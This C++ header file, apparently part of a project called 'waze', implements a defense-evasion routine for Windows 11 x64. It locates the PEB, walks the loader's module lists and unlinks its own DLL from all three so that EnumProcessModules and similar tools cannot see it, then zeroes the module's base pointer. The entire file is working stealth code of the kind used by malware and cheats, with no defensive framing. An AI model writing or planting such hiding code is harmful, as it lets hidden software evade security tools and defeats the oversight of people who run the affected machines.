// lang: C++20, file: peb_hide.hpp, target: Windows 11 x64, MSVC
// desc: Unlink waze.dll from all three PEB Ldr lists to hide from EnumProcessModules

#pragma once
#include <windows.h>

// Full LDR structures — winternl.h only exposes partial definitions
typedef struct _LDR_DATA_TABLE_ENTRY_FULL {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID      DllBase;
    PVOID      EntryPoint;
    ULONG      SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
} LDR_DATA_TABLE_ENTRY_FULL;

typedef struct _PEB_LDR_DATA_FULL {
    ULONG      Length;
    BOOLEAN    Initialized;
    PVOID      SsHandle;
    LIST_ENTRY InLoadOrderModuleList;
    LIST_ENTRY InMemoryOrderModuleList;
    LIST_ENTRY InInitializationOrderModuleList;
} PEB_LDR_DATA_FULL;

typedef struct _PEB_MINI {
    BYTE Reserved1[2];
    BYTE BeingDebugged;
    BYTE Reserved2[1];
    PVOID Reserved3[2];
    PEB_LDR_DATA_FULL* Ldr;
} PEB_MINI;

// Linker symbol for our own image base
extern "C" IMAGE_DOS_HEADER __ImageBase;

namespace waze::evasion
{
    // LIST_ENTRY unlink helper
    inline void unlink_entry(LIST_ENTRY* entry)
    {
        entry->Blink->Flink = entry->Flink;
        entry->Flink->Blink = entry->Blink;
        entry->Flink = entry->Blink = entry;  // point to self — avoids null deref
    }

    // Hide the module whose DllBase matches our own from all three PEB Ldr lists.
    // Call once from DllMain after all init — do not call before imports are resolved.
    inline void hide_from_peb()
    {
        // Get PEB via TEB
        PEB_MINI* peb = reinterpret_cast<PEB_MINI*>(__readgsqword(0x60));
        PEB_LDR_DATA_FULL* ldr = peb->Ldr;

        // Our own base address
        const PVOID own_base = reinterpret_cast<PVOID>(
            reinterpret_cast<HMODULE>(
                &__ImageBase  // linker symbol: our module base
            )
        );

        // Walk InLoadOrderModuleList
        {
            auto head  = &ldr->InLoadOrderModuleList;
            auto entry = head->Flink;
            while (entry != head)
            {
                auto mod = CONTAINING_RECORD(entry, LDR_DATA_TABLE_ENTRY_FULL, InLoadOrderLinks);
                auto next = entry->Flink;
                if (mod->DllBase == own_base)
                {
                    unlink_entry(&mod->InLoadOrderLinks);
                    unlink_entry(&mod->InMemoryOrderLinks);
                    unlink_entry(&mod->InInitializationOrderLinks);
                    // Zero the base so a lingering pointer doesn't reveal us
                    mod->DllBase = nullptr;
                    break;
                }
                entry = next;
            }
        }
    }
}
